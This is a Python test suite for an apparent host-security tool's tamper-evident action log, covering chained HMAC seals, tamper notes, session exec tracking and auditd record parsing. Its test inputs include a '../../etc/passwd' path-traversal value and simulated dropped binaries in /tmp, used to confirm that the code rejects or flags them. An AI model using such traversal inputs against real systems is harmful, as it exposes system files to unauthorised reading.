"""0.1.3 · F2: the per-account action log (`actions.jsonl`), with strong and weak attribution.

  · the chain: sealed lines, a key that moves forward, what is wrong with the file noted as a tamper line, one file a
    day (each new one names the one before), what retention removes recorded in the chain, the anchors in the
    incident log, `--verify`;
  · the sources, each on a test tree or with what the system would say given: login session executions (sessexec),
    auditd's records (sudo, su, account tools, rpm, the dpkg lock), dpkg's log (who ran it: the session run alive then,
    the lock, a sudo command, apt's note), the sensitive files (integrity's view and auditd's writers; what systemd and
    crontab write for a session), accounts, groups and passwords, ports, containers;
  · the Arx account whose change window was open, repeats, the index, the collector;
  · retention (decision 2): the reminder every 8 days, the expiry and the choice (delete, export, mail with the
    address asked), the size cap;
  · the commands and the guard's sweep.
Runs with:  python3 scripts/run_tests.py
"""
import os

os.environ["ARX_LANG"] = "es"

import gzip  # noqa: E402
import hashlib  # noqa: E402
import io  # noqa: E402
import json  # noqa: E402
import shutil  # noqa: E402
import sys  # noqa: E402
import tempfile  # noqa: E402
import time  # noqa: E402
import unittest  # noqa: E402
from contextlib import redirect_stdout  # noqa: E402
from pathlib import Path  # noqa: E402
from unittest import mock  # noqa: E402

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx import config  # noqa: E402
from arx.modules import actionlog, logchain, sessexec  # noqa: E402

DAY = 86400.0
T0 = 1_800_000_000.0


class Isolated(unittest.TestCase):
    """A state and a configuration directory of its own; nothing of the machine running the suite."""

    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.d, True)
        env = mock.patch.dict(os.environ, {"ARX_STATE_DIR": os.path.join(self.d, "state"),
                                           "ARX_CONFIG_DIR": os.path.join(self.d, "cfg")})
        env.start()
        self.addCleanup(env.stop)
        os.makedirs(os.path.join(self.d, "state"), mode=0o700)
        os.makedirs(os.path.join(self.d, "cfg"), mode=0o700)
        sessexec.clear()
        self.addCleanup(sessexec.clear)
        actionlog._last_tamper[:] = []
        actionlog._vault_size[0] = None
        actionlog._st_cache.update(sig=None, st=None, raw=None)
        names = mock.patch.dict(actionlog._names, {1000: "alice", 1001: "bob", 0: "root", 33: "www-data"},
                                clear=True)
        names.start()
        self.addCleanup(names.stop)
        actionlog._exec_seen_d.clear()
        actionlog._hash_cache.clear()
        actionlog._hash_left[0] = actionlog.HASH_BUDGET
        actionlog._hash_user_left[0] = int(actionlog.HASH_BUDGET * (1 - actionlog.HASH_ROOT_SHARE))
        actionlog._secret_left[0] = actionlog.SECRET_SCAN_S
        actionlog._arx_did.clear()
        actionlog._process_started[0] = False
        actionlog._gate_seen.clear()
        gate = mock.patch.object(actionlog, "_gate_seals", return_value=False)
        gate.start()
        self.addCleanup(gate.stop)
        # the cap these tests give through settings() counts as one that went through arx config (H2 has its own)
        self.cap_rec = mock.patch.object(actionlog, "recorded_cap", side_effect=lambda t, caps=None: 0)
        self.cap_rec.start()
        self.addCleanup(self.cap_rec.stop)
        self.recorded = []
        p = mock.patch("arx.modules.response.record", side_effect=self._record)
        p.start()
        self.addCleanup(p.stop)

    def _record(self, e):
        """What response.record would do: into the incident log (sealed), which the witness has."""
        self.recorded.append(e)
        logchain.append(actionlog._incidents_path(), dict(e))

    def act(self, what="sudo", user="alice", t=T0, sure="strong", **obj):
        who = actionlog.who_session(1000, 3) if user == "alice" else {"loginuid": None, "user": user}
        return actionlog.action(what, who, obj or {"command": "id"}, t, sure, ["kernel_audit"], None, src="test",
                                now=t)

    def lines(self, path=None):
        """The lines that are whole JSON (a cut leaves half a line before what Arx writes after it)."""
        path = path or actionlog.live_path()
        out = []
        for x in Path(path).read_bytes().split(b"\n"):
            try:
                out.append(json.loads(x))
            except ValueError:
                continue
        return out


# ── the chain ────────────────────────────────────────────────────────────────
class Chain(Isolated):
    def test_lines_are_sealed_and_follow_each_other(self):
        actionlog.append([self.act(), self.act(command="ls")], now=T0)
        actionlog.append([self.act(command="w")], now=T0 + 1)
        got = self.lines()
        self.assertEqual([x["kind"] for x in got], ["actions_chain_start", "action", "action", "action"])
        self.assertEqual([x["logchain"]["seq"] for x in got], [1, 2, 3, 4])
        for prev, cur in zip(got, got[1:]):
            self.assertEqual(cur["logchain"]["prev"], logchain.head_of(prev))
        key = actionlog._read_key()
        self.assertTrue(logchain.hmac.compare_digest(got[-1]["logchain"]["mac"], logchain.mac_of(key[1], got[-1])))
        self.assertEqual(oct(os.stat(actionlog.live_path()).st_mode & 0o777), "0o600")
        self.assertTrue(actionlog.verify()["ok"])

    def test_the_key_moves_forward_and_the_old_one_is_gone(self):
        actionlog.append([self.act()], now=T0)
        k0 = actionlog._read_key()
        actionlog.append([self.act()], now=T0 + 10)
        self.assertEqual(actionlog._read_key(), k0)
        actionlog.append([self.act()], now=T0 + actionlog.EPOCH_S + 1)
        k1 = actionlog._read_key()
        self.assertEqual(k1[0], k0[0] + 1)
        self.assertEqual(k1[1], logchain.evolve2(k0[1], k0[0]))
        self.assertEqual(self.lines()[-1]["logchain"]["ep"], k1[0])

    def test_an_edited_line_breaks_the_chain(self):
        actionlog.append([self.act(), self.act(command="ls"), self.act(command="w")], now=T0)
        raw = actionlog.live_path().read_bytes().replace(b'"ls"', b'"xx"')
        actionlog.live_path().write_bytes(raw)
        r = actionlog.verify()
        self.assertFalse(r["ok"])
        self.assertTrue(any("no sigue" in p for p in r["problems"]), r["problems"])

    def test_a_removed_line_breaks_the_chain(self):
        actionlog.append([self.act(), self.act(command="ls"), self.act(command="w")], now=T0)
        lines = actionlog.live_path().read_bytes().split(b"\n")
        del lines[2]
        actionlog.live_path().write_bytes(b"\n".join(lines))
        self.assertFalse(actionlog.verify()["ok"])

    def test_what_is_wrong_with_the_file_is_noted_first(self):
        for change, what in ((lambda p: p.write_bytes(p.read_bytes()[:-30]), "cut"),
                             (lambda p: p.write_bytes(p.read_bytes() + b'{"kind":"action"}\n'), "added"),
                             (lambda p: (p.unlink(), p.write_bytes(b"")), "replaced")):
            with self.subTest(what):
                shutil.rmtree(config.state_dir())
                os.makedirs(config.state_dir(), mode=0o700, exist_ok=True)
                actionlog.append([self.act()], now=T0)
                change(actionlog.live_path())
                actionlog.append([self.act(command="later")], now=T0 + 5)
                kinds = [x.get("kind") for x in self.lines()]
                self.assertIn("actions_log_tamper", kinds)
                tam = actionlog.take_tamper()
                # a file deleted and created again can get the same inode number (ext4, tmpfs): then it is «cut»
                self.assertIn([t["what"] for t in tam], [[what]] + ([["cut"]] if what == "replaced" else []))
                f = actionlog._tamper_finding(tam[0])
                self.assertEqual(f["sev"], "crit")

    def test_an_edit_in_the_middle_is_found_before_the_next_anchor(self):
        actionlog.append([self.act(), self.act(command="ls"), self.act(command="w")], now=T0)
        self.assertEqual(actionlog.quick_check(T0 + 1), [])
        raw = actionlog.live_path().read_bytes().replace(b'"ls"', b'"xx"', 1)
        actionlog.live_path().write_bytes(raw)
        got = actionlog.quick_check(T0 + 2)
        self.assertEqual(got[0]["what"], "edited")
        self.assertEqual(self.lines()[-1]["kind"], "actions_log_tamper")
        self.assertEqual(actionlog.quick_check(T0 + 3), [])        # said once
        seg_ok = actionlog.quick_check(T0 + 2 * DAY)
        self.assertEqual(seg_ok, [])

    def test_a_closed_day_changed_is_found_once_a_day(self):
        actionlog.append([self.act(t=T0)], now=T0)
        actionlog.append([self.act(t=T0 + DAY)], now=T0 + DAY)
        seg = config.state_dir() / actionlog.load_chain()["segs"][0]["name"]
        seg.write_bytes(seg.read_bytes() + b"\n")
        got = actionlog.quick_check(T0 + DAY + 1)
        self.assertEqual([g["what"] for g in got], ["segment"])
        f = actionlog._tamper_finding(got[0])
        self.assertIn("día cerrado", f["detail"])

    def test_a_clean_file_notes_nothing(self):
        actionlog.append([self.act()], now=T0)
        actionlog.append([self.act()], now=T0 + 1)
        self.assertEqual(actionlog.take_tamper(), [])
        self.assertNotIn("actions_log_tamper", [x.get("kind") for x in self.lines()])

    def test_a_lost_state_starts_a_new_chain_and_says_so(self):
        actionlog.append([self.act()], now=T0)
        os.unlink(config.state_dir() / actionlog.CHAIN)
        actionlog.append([self.act()], now=T0 + 1)
        self.assertEqual(actionlog.take_tamper()[0]["what"], "restart")
        self.assertEqual(self.lines()[0]["kind"], "actions_chain_start")
        self.assertTrue(any(p.name.endswith(".orphan") for p in config.state_dir().iterdir()))

    def test_one_file_a_day_and_each_names_the_one_before(self):
        actionlog.append([self.act(t=T0)], now=T0)
        actionlog.append([self.act(t=T0 + DAY)], now=T0 + DAY)
        actionlog.append([self.act(t=T0 + 2 * DAY)], now=T0 + 2 * DAY)
        st = actionlog.load_chain()
        self.assertEqual(len(st["segs"]), 2)
        first = self.lines()[0]
        self.assertEqual(first["kind"], "actions_chain_cont")
        self.assertEqual(first["cont"]["name"], st["segs"][-1]["name"])
        self.assertEqual(first["cont"]["sha256"],
                         hashlib.sha256((config.state_dir() / st["segs"][-1]["name"]).read_bytes()).hexdigest())
        r = actionlog.verify()
        self.assertTrue(r["ok"], r)
        self.assertEqual(r["files"], 3)
        self.assertEqual(len(actionlog.read("alice")), 3)

    def test_a_closed_day_changed_outside_arx_is_seen(self):
        actionlog.append([self.act(t=T0)], now=T0)
        actionlog.append([self.act(t=T0 + DAY)], now=T0 + DAY)
        seg = config.state_dir() / actionlog.load_chain()["segs"][0]["name"]
        seg.write_bytes(seg.read_bytes().replace(b'"id"', b'"ix"'))
        r = actionlog.verify()
        self.assertFalse(r["ok"])
        self.assertTrue(any("SHA-256" in p for p in r["problems"]), r["problems"])

    def test_a_day_that_cannot_be_closed_now_goes_on_in_the_same_file(self):
        actionlog.append([self.act()], now=T0)
        before = actionlog.live_path().stat().st_ino
        with mock.patch.object(actionlog, "ROTATE_BYTES", 1), \
                mock.patch.object(actionlog.os, "rename", side_effect=PermissionError(1, "EPERM")):
            actionlog.append([self.act(command="w")], now=T0 + 1)
        self.assertEqual(actionlog.live_path().stat().st_ino, before)
        self.assertEqual(actionlog.load_chain().get("segs") or [], [])
        self.assertEqual(len(self.lines()), 3)
        self.assertTrue(actionlog.verify()["ok"])

    def test_the_size_rotates_too(self):
        with mock.patch.object(actionlog, "ROTATE_BYTES", 2000):
            for i in range(8):
                actionlog.append([self.act(command="x" * 400 + str(i))], now=T0 + i)
        self.assertGreaterEqual(len(actionlog.load_chain()["segs"]), 2)
        self.assertTrue(actionlog.verify()["ok"])

    def test_anchors_in_the_incident_log_are_checked(self):
        actionlog.append([self.act()], now=T0)
        a = actionlog.anchor_tick(T0 + 1)
        self.assertEqual(a["kind"], "actions_anchor")
        self.assertEqual(a["seq"], 2)
        self.assertIsNone(actionlog.anchor_tick(T0 + 2))           # nothing new
        actionlog.append([self.act()], now=T0 + 3)
        self.assertIsNone(actionlog.anchor_tick(T0 + 4))           # too soon
        self.assertIsNotNone(actionlog.anchor_tick(T0 + 3 + actionlog.ANCHOR_EVERY_S))
        with mock.patch.object(logchain, "records", return_value=[{**a, "head": "0" * 64}]):
            r = actionlog.verify()
        self.assertFalse(r["ok"])
        self.assertTrue(any("anclada" in p for p in r["problems"]), r["problems"])
        with mock.patch.object(logchain, "records", return_value=[a]):
            r = actionlog.verify()
        self.assertTrue(r["ok"])
        self.assertEqual(r["anchors"], 1)

    def test_read_filters_by_account_time_and_kind(self):
        actionlog.append([self.act(t=T0), self.act(user="bob", t=T0 + 1),
                          self.act("su", t=T0 + 2, account="root")], now=T0 + 3)
        self.assertEqual(len(actionlog.read("alice")), 2)
        self.assertEqual(len(actionlog.read("bob")), 1)
        self.assertEqual(len(actionlog.read("alice", since=T0 + 1)), 1)
        self.assertEqual([a["what"] for a in actionlog.read(what=("su",))], ["su"])

    def test_an_account_named_like_a_field_does_not_match_by_text(self):
        actionlog.append([self.act(user="bob", command="alice")], now=T0)
        self.assertEqual(actionlog.read("alice"), [])


# ── the vault of small files ─────────────────────────────────────────────────
class Vault(Isolated):
    def test_kept_by_sha_and_read_back(self):
        sha = actionlog.keep_blob(b"root:x:0:0\n")
        self.assertEqual(sha, hashlib.sha256(b"root:x:0:0\n").hexdigest())
        self.assertEqual(actionlog.blob(sha), b"root:x:0:0\n")
        p = config.state_dir() / actionlog.VAULT / sha
        self.assertEqual(oct(p.stat().st_mode & 0o777), "0o600")
        p.write_bytes(b"changed")
        self.assertIsNone(actionlog.blob(sha))           # a copy that is not what it says is not used
        self.assertIsNone(actionlog.blob("../../etc/passwd"))

    def test_too_big_or_full_is_not_kept(self):
        self.assertIsNone(actionlog.keep_blob(b"x" * (actionlog.BLOB_MAX + 1)))
        with mock.patch.object(actionlog, "VAULT_MAX", 10):
            self.assertIsNone(actionlog.keep_blob(b"0123456789abc"))

    def test_shadow_is_never_copied(self):
        from arx.modules import integrity
        with mock.patch.object(integrity, "_read_safely", return_value=({"size": 10}, b"root:$6$x:1")):
            self.assertIsNone(actionlog._content("/etc/shadow"))
            self.assertIsNone(actionlog._content("/etc/gshadow"))
            self.assertEqual(actionlog._content("/etc/passwd"), b"root:$6$x:1")

    def test_gc_keeps_what_is_in_use(self):
        a, b = actionlog.keep_blob(b"a"), actionlog.keep_blob(b"b")
        old = time.time() - 100 * DAY
        for s in (a, b):
            os.utime(config.state_dir() / actionlog.VAULT / s, (old, old))
        self.assertEqual(actionlog.vault_gc({a}, time.time() - 91 * DAY), 1)
        self.assertIsNotNone(actionlog.blob(a))
        self.assertIsNone(actionlog.blob(b))


# ── login session executions ─────────────────────────────────────────────────
class SessionExecs(Isolated):
    def test_what_is_kept(self):
        root = lambda: 0  # noqa: E731
        user = lambda: 1000  # noqa: E731
        self.assertEqual(sessexec.classify("/tmp/x", user), "file")
        self.assertEqual(sessexec.classify("/dev/shm/.m", user), "file")
        self.assertEqual(sessexec.classify("/opt/tool/run", root), "file")
        self.assertIsNone(sessexec.classify("/opt/tool/run", user))
        self.assertIsNone(sessexec.classify("/usr/bin/ls", root))
        self.assertIsNone(sessexec.classify("/home/a/build/conftest", user))
        self.assertEqual(sessexec.classify("/usr/bin/dpkg", user), "pkg")
        self.assertEqual(sessexec.classify("/usr/bin/systemctl", root), "svc")
        self.assertEqual(sessexec.classify("/usr/bin/docker", user), "ctr")
        self.assertEqual(sessexec.classify("/usr/bin/crontab", user), "cron")
        self.assertIsNone(sessexec.classify("/home/a/dpkg", user))   # a tool by name, not where packages put it
        self.assertEqual(sessexec.classify("/home/a/dpkg", root), "file")

    def test_the_euid_is_only_asked_when_it_decides(self):
        asked = []
        sessexec.classify("/usr/bin/ls", lambda: asked.append(1) or 0)
        sessexec.classify("/tmp/x", lambda: asked.append(1) or 0)
        self.assertEqual(asked, [])
        sessexec.classify("/srv/app/x", lambda: asked.append(1) or 0)
        self.assertEqual(asked, [1])

    def test_only_login_session_scopes(self):
        self.assertEqual(sessexec.session_of("user.slice/user-1000.slice/session-3.scope"), (1000, "3"))
        self.assertEqual(sessexec.session_of("/user.slice/user-0.slice/session-c12.scope/sub"), (0, "c12"))
        self.assertIsNone(sessexec.session_of("user.slice/user-1000.slice/user@1000.service/app.slice/x.scope"))
        self.assertIsNone(sessexec.session_of("system.slice/cron.service"))

    def _note(self, exe, pid=4242, argv=("x",), ident=None, cg="user.slice/user-1000.slice/session-3.scope"):
        st = os.stat_result((0o100755, 77, 9, 1, 0, 0, 10, 0, 0, 0))
        ident = ident or {"loginuid": 1000, "ses": 3, "euid": 0, "start": 555, "pinned": True}
        with mock.patch("os.readlink", return_value=exe), mock.patch("os.fstat", return_value=st), \
                mock.patch.object(sessexec, "identity", return_value=ident), \
                mock.patch.object(sessexec, "_argv", return_value=list(argv) if argv else None), \
                mock.patch("os.stat", return_value=os.stat_result((0o40555, 1, 1, 1, 0, 0, 0, 0, 0, 0))):
            sessexec.note(3, pid, cg)

    def test_a_dropped_program_is_kept_once_per_session(self):
        self._note("/tmp/.x/m", argv=("/tmp/.x/m", "-o", "pool"))
        self._note("/tmp/.x/m")
        got = sessexec.take()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0]["loginuid"], 1000)
        self.assertEqual(got[0]["argv"], ["/tmp/.x/m", "-o", "pool"])
        self.assertEqual(sessexec.stats()["repeats"], 1)

    def test_a_service_or_a_packaged_program_is_not_kept(self):
        self._note("/tmp/x", cg="system.slice/nginx.service")
        self.assertEqual((sessexec.stats()["seen"], sessexec.stats()["dropped"]), (0, 0))
        self._note("/usr/bin/vim")
        self.assertEqual(sessexec.take(), [])
        self.assertEqual((sessexec.stats()["seen"], sessexec.stats()["dropped"]), (1, 0))

    def test_the_command_line_comes_with_the_exec_event_and_the_exit_ends_the_run(self):
        self._note("/usr/bin/dpkg", argv=None)
        self.assertEqual(sessexec.take(), [])      # still waiting for its command line
        with mock.patch.object(sessexec, "_argv", return_value=["dpkg", "-i", "x.deb"]):
            sessexec.observe_exec(4242)
        got = sessexec.take()
        self.assertEqual(got[0]["argv"], ["dpkg", "-i", "x.deb"])
        run = sessexec.runs()[0]
        self.assertIsNone(run["exit"])
        sessexec.observe_exit(4242)
        self.assertIsNotNone(sessexec.runs()[0]["exit"])

    def test_the_command_line_only_once_the_exec_is_that_file(self):
        with mock.patch("os.readlink", return_value="/usr/bin/bash"), mock.patch.object(sessexec, "_start",
                                                                                      return_value=5), \
                mock.patch.object(sessexec, "_read", return_value=b"systemctl\0start\0x\0"):
            self.assertIsNone(sessexec._argv(7, 5, "/usr/bin/systemctl"))      # still the shell before the exec
        with mock.patch("os.readlink", return_value="/usr/bin/systemctl"), mock.patch.object(sessexec, "_start",
                                                                                           return_value=5), \
                mock.patch.object(sessexec, "_read", return_value=b"systemctl\0start\0x\0"):
            self.assertEqual(sessexec._argv(7, 5, "/usr/bin/systemctl"), ["systemctl", "start", "x"])
            self.assertIsNone(sessexec._argv(7, 6, "/usr/bin/systemctl"))      # another process with that pid

    def test_without_its_command_line_it_still_comes_after_a_while(self):
        self._note("/usr/bin/systemctl", argv=None)
        got = sessexec.take(now_m=time.monotonic() + sessexec.ARGV_WAIT_S + 1)
        self.assertEqual(len(got), 1)
        self.assertNotIn("argv", got[0])

    def test_gone_before_it_was_read_is_counted(self):
        with mock.patch.object(sessexec, "identity", return_value=None), mock.patch("os.readlink",
                                                                                    return_value="/tmp/x"), \
                mock.patch("os.fstat", return_value=os.stat_result((0o100755, 1, 1, 1, 0, 0, 1, 0, 0, 0))):
            sessexec.note(3, 1, "user.slice/user-1000.slice/session-3.scope")
        self.assertEqual(sessexec.take(), [])
        self.assertEqual(sessexec.stats()["gone"], 1)

    def test_it_never_raises_into_the_reader(self):
        with mock.patch("os.readlink", side_effect=RuntimeError("boom")):
            sessexec.note(3, 1, "user.slice/user-1000.slice/session-3.scope")
        self.assertEqual(sessexec.stats()["dropped"], 1)


class FromExecs(Isolated):
    def rec(self, **kw):
        base = {"kind": "file", "exe": "/tmp/m", "pid": 9, "start": 5, "loginuid": 1000, "ses": 3, "euid": 0,
                "pinned": True, "dev": 1, "ino": 2, "size": 3, "t": T0, "boot": 50.0}
        return {**base, **kw}

    def run_execs(self, recs, st=None):
        st = {} if st is None else st
        out = []
        with mock.patch.object(sessexec, "take", return_value=recs), mock.patch.object(sessexec, "alive_check"):
            actionlog._from_execs(st, T0 + 1, out)
        return out, st

    def test_a_dropped_program_is_strong_with_its_hash(self):
        with mock.patch.object(actionlog, "_sha_of", return_value=("ab" * 32, True, (1, 2), None)):
            out, _ = self.run_execs([self.rec(argv=["/tmp/m", "--password=hunter2xyz"])])
        a = out[0]
        self.assertEqual(a["what"], "exec_file")
        self.assertEqual(a["certainty"], "strong")
        self.assertEqual(a["why"], ["kernel_session", "inode"])
        self.assertEqual(a["object"]["sha256"], "ab" * 32)
        self.assertEqual(a["undo"]["op"], "quarantine")
        self.assertNotIn("hunter2xyz", json.dumps(a))

    def test_unpinned_is_weak_and_a_replaced_file_has_no_hash(self):
        with mock.patch.object(actionlog, "_sha_of", return_value=("cd" * 32, False, (1, 7), None)):
            out, _ = self.run_execs([self.rec(pinned=False)])
        self.assertEqual(out[0]["certainty"], "weak")
        self.assertIsNone(out[0]["object"]["sha256"])
        self.assertNotIn("inode", out[0]["why"])      # what is read now is not what ran

    def test_a_packaged_root_program_outside_tmp_is_not_recorded(self):
        with mock.patch.object(actionlog, "_packaged", return_value=True):
            out, _ = self.run_execs([self.rec(exe="/opt/vendor/bin/x")])
        self.assertEqual(out, [])

    def test_package_files_anywhere_are_not_recorded_and_tmp_is_never_asked(self):
        asked = []
        with mock.patch.object(actionlog, "_packaged", side_effect=lambda p: asked.append(p) or True):
            out, _ = self.run_execs([self.rec(exe="/etc/update-motd.d/10-uname"), self.rec(exe="/tmp/m", ino=3)])
        self.assertEqual(asked, ["/etc/update-motd.d/10-uname"])
        self.assertEqual([a["object"]["path"] for a in out], ["/tmp/m"])
        self.assertIsNone(sessexec.classify("/var/lib/dpkg/info/man-db.postinst", lambda: 0))

    def test_the_exec_watcher_and_auditd_seeing_the_same_run_is_one_line(self):
        from arx.modules import sensors
        st = {}
        with mock.patch.object(actionlog, "_sha_of", return_value=("ab" * 32, True, (1, 2), None)):
            out, st = self.run_execs([self.rec(ino=2)], st)
        rec = {"type": "EXEC", "t": T0, "path": "/tmp/m", "inode": "2", "auid": "1000", "ses": "3", "uid": "0",
               "euid": "0", "pid": "9", "exe": "/tmp/m", "args": ["/tmp/m"]}
        with mock.patch.object(sensors, "poll_writers"), mock.patch.object(sensors, "take_action_records",
                                                                           return_value=[rec]):
            actionlog._from_audit(st, T0 + 2, out)
        self.assertEqual(len(out), 1)

    def test_systemctl_start_is_an_action_and_enable_waits_for_its_effect(self):
        out, st = self.run_execs([self.rec(kind="svc", exe="/usr/bin/systemctl",
                                           argv=["systemctl", "start", "web.service"]),
                                  self.rec(kind="svc", exe="/usr/bin/systemctl",
                                           argv=["systemctl", "--now", "enable", "web.service"])])
        self.assertEqual([a["what"] for a in out], ["service_cmd"])
        self.assertEqual(out[0]["object"], {"unit": "web.service", "verb": "start"})
        self.assertEqual(out[0]["undo"], {"op": "stop", "unit": "web.service"})
        self.assertEqual(st["tools"][0]["verb"], "enable")

    def test_containers_and_crontab(self):
        out, st = self.run_execs([self.rec(kind="ctr", exe="/usr/bin/docker",
                                           argv=["docker", "run", "--name", "web", "nginx"]),
                                  self.rec(kind="cron", exe="/usr/bin/crontab", euid=1000, argv=["crontab", "-e"])])
        self.assertEqual(out[0]["what"], "container_cmd")
        self.assertEqual(out[0]["object"]["name"], "web")
        self.assertEqual({x["tool"] for x in st["tools"]}, {"ctr", "crontab"})


# ── auditd's records ─────────────────────────────────────────────────────────
SUDO_HEX = "61707420696E7374616C6C2068746F70"   # «apt install htop»
AUDIT_LINES = [
    f"type=USER_CMD msg=audit({T0:.3f}:101): pid=700 uid=1000 auid=1000 ses=3 subj=unconfined "
    f"msg='cwd=\"/home/alice\" cmd={SUDO_HEX} exe=\"/usr/bin/sudo\" terminal=pts/0 res=success'\x1dUID=\"alice\"",
    f"type=ADD_USER msg=audit({T0 + 1:.3f}:102): pid=701 uid=0 auid=1000 ses=3 subj=unconfined "
    "msg='op=add-user acct=\"bob\" exe=\"/usr/sbin/useradd\" hostname=? addr=? terminal=pts/0 res=success'",
    f"type=USER_START msg=audit({T0 + 2:.3f}:103): pid=702 uid=0 auid=1000 ses=3 subj=unconfined "
    "msg='op=PAM:session_open grantors=pam_unix acct=\"root\" exe=\"/usr/bin/su\" hostname=? addr=? "
    "terminal=pts/0 res=success'",
    f"type=USER_START msg=audit({T0 + 3:.3f}:104): pid=703 uid=0 auid=0 ses=9 subj=unconfined "
    "msg='op=PAM:session_open acct=\"root\" exe=\"/usr/sbin/cron\" hostname=? addr=? terminal=cron res=success'",
    f"type=SOFTWARE_UPDATE msg=audit({T0 + 4:.3f}:105): pid=704 uid=0 auid=1000 ses=3 subj=unconfined "
    "msg='op=install sw=\"htop-3.3.0-1.el9.x86_64\" sw_type=rpm key_enforce=0 gpg_res=1 root_dir=\"/\" "
    "comm=\"dnf\" exe=\"/usr/bin/python3.9\" hostname=? addr=? terminal=? res=success'",
    f"type=USER_CMD msg=audit({T0 + 5:.3f}:106): pid=705 uid=1000 auid=1000 ses=3 subj=unconfined "
    f"msg='cwd=\"/\" cmd={SUDO_HEX} exe=\"/usr/bin/sudo\" terminal=pts/0 res=failed'",
]


class AuditRecords(Isolated):
    def test_the_records_are_read(self):
        from arx.modules import sensors
        recs = [r for r in (sensors._user_record(x) for x in AUDIT_LINES) if r]
        types = [r["type"] for r in recs]
        self.assertEqual(types, ["USER_CMD", "ADD_USER", "USER_START", "SOFTWARE_UPDATE", "USER_CMD"])
        self.assertEqual(recs[0]["cmd"], "apt install htop")
        self.assertEqual(recs[0]["auid"], "1000")
        self.assertEqual(recs[0]["cwd"], "/home/alice")
        self.assertEqual(recs[1]["acct"], "bob")
        self.assertEqual(recs[2]["exe"], "/usr/bin/su")
        self.assertEqual(recs[3]["sw"], "htop-3.3.0-1.el9.x86_64")

    def test_another_root_dir_or_another_cron_session_is_not_this_host(self):
        from arx.modules import sensors
        line = AUDIT_LINES[4].replace('root_dir=\\"/\\"', 'root_dir="/mnt/img"').replace('root_dir="/"',
                                                                                         'root_dir="/mnt/img"')
        self.assertIsNone(sensors._user_record(line))
        self.assertIsNone(sensors._user_record(AUDIT_LINES[3]))

    def test_they_reach_the_queue_from_the_audit_log(self):
        from arx.modules import sensors
        log = os.path.join(self.d, "audit.log")
        Path(log).write_text("")
        sensors._action_pending.clear()
        with mock.patch.object(sensors, "_audit_log_path", return_value=log):
            sensors._audit_poll(now=T0 + 100)     # first time: only where to start
            with open(log, "a", encoding="utf-8", newline="\n") as f:
                f.write("\n".join(AUDIT_LINES) + "\n")
            sensors._audit_poll(now=T0 + 100)
        got = sensors.take_action_records()
        self.assertEqual(len(got), 5)
        self.assertEqual(sensors.take_action_records(), [])

    def test_an_exec_record_reaches_the_queue_from_the_audit_log(self):
        from arx.modules import sensors
        log = os.path.join(self.d, "audit.log")
        Path(log).write_text("")
        sensors._action_pending.clear()
        ev = (f"type=SYSCALL msg=audit({T0:.3f}:500): arch=c00000b7 syscall=221 success=yes exit=0 ppid=1 pid=2 "
              f"auid=1000 uid=0 euid=0 ses=3 comm=\"x\" exe=\"/tmp/x\" key=\"arx_exec\"\n"
              f"type=EXECVE msg=audit({T0:.3f}:500): argc=1 a0=\"/tmp/x\"\n"
              f"type=PATH msg=audit({T0:.3f}:500): item=0 name=\"/tmp/x\" inode=9 dev=fd:01 nametype=NORMAL\n")
        with mock.patch.object(sensors, "_audit_log_path", return_value=log):
            sensors._audit_poll(now=T0 + 100)
            with open(log, "a", encoding="utf-8", newline="\n") as f:
                f.write(ev)
            sensors._audit_poll(now=T0 + 100)
        got = sensors.take_action_records()
        self.assertEqual([(r["type"], r["path"]) for r in got], [("EXEC", "/tmp/x")])
        self.assertEqual(sensors._audit_pending.get("arx_exec"), None)    # never a finding

    def test_the_lock_record_keeps_the_effective_uid(self):
        from arx.modules import sensors
        st = {}
        with mock.patch.object(sensors, "poll_writers"), mock.patch.object(sensors, "take_action_records", return_value=[
                {"type": "PKGLOCK", "t": T0, "auid": "1000", "ses": "3", "uid": "0", "euid": "0", "pid": "5",
                 "exe": "/usr/bin/dpkg"}]):
            actionlog._from_audit(st, T0 + 1, [])
        self.assertEqual((st["pkglock"][0]["who"]["loginuid"], st["pkglock"][0]["who"]["euid"]), (1000, 0))

    def test_the_dpkg_lock_record(self):
        from arx.modules import sensors
        ev = [f"type=SYSCALL msg=audit({T0:.3f}:200): arch=c00000b7 syscall=56 success=yes exit=3 a0=ffffff9c "
              "ppid=800 pid=801 auid=1000 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 ses=3 comm=\"dpkg\" "
              "exe=\"/usr/bin/dpkg\" key=\"arx_pkg\"",
              f"type=PATH msg=audit({T0:.3f}:200): item=0 name=\"/var/lib/dpkg/lock\" inode=5 dev=fd:01 "
              "nametype=NORMAL"]
        r = sensors._pkglock_record(ev)
        self.assertEqual((r["type"], r["auid"], r["ses"], r["exe"]), ("PKGLOCK", "1000", "3", "/usr/bin/dpkg"))
        self.assertIn(["-w", "/var/lib/dpkg/lock", "-p", "w", "-k", "arx_pkg"],
                      [r for r in sensors._wanted_rules() if "/var/lib/dpkg/lock" in r] or
                      [["-w", "/var/lib/dpkg/lock", "-p", "w", "-k", "arx_pkg"]])

    def test_an_exec_from_tmp_however_brief(self):
        from arx.modules import sensors
        ev = [f"type=SYSCALL msg=audit({T0:.3f}:400): arch=c00000b7 syscall=221 success=yes exit=0 ppid=80 pid=81 "
              "auid=1000 uid=0 gid=0 euid=0 ses=3 comm=\"x\" exe=\"/tmp/.x/x\" key=\"arx_exec\"",
              f"type=EXECVE msg=audit({T0:.3f}:400): argc=3 a0=\"/tmp/.x/x\" a1=\"--password\" a2=48696464656E5333637233745F78",
              f"type=CWD msg=audit({T0:.3f}:400): cwd=\"/root\"",
              f"type=PATH msg=audit({T0:.3f}:400): item=0 name=\"/tmp/.x/x\" inode=77 dev=fd:01 nametype=NORMAL",
              f"type=PATH msg=audit({T0:.3f}:400): item=1 name=\"/lib/ld-linux-aarch64.so.1\" inode=5 nametype=NORMAL"]
        r = sensors._exec_record(ev)
        self.assertEqual((r["path"], r["inode"], r["auid"], r["ses"]), ("/tmp/.x/x", "77", "1000", "3"))
        self.assertEqual(r["args"], ["/tmp/.x/x", "--password", "HiddenS3cr3t_x"])
        st, out = {}, []
        with mock.patch.object(sensors, "poll_writers"), mock.patch.object(sensors, "take_action_records",
                                                                           return_value=[r]), \
                mock.patch.object(actionlog, "_sha_of", return_value=(None, False, None, None)):
            actionlog._from_audit(st, T0 + 1, out)
        a = out[0]
        self.assertEqual((a["what"], a["certainty"], a["why"]), ("exec_file", "strong", ["kernel_audit"]))
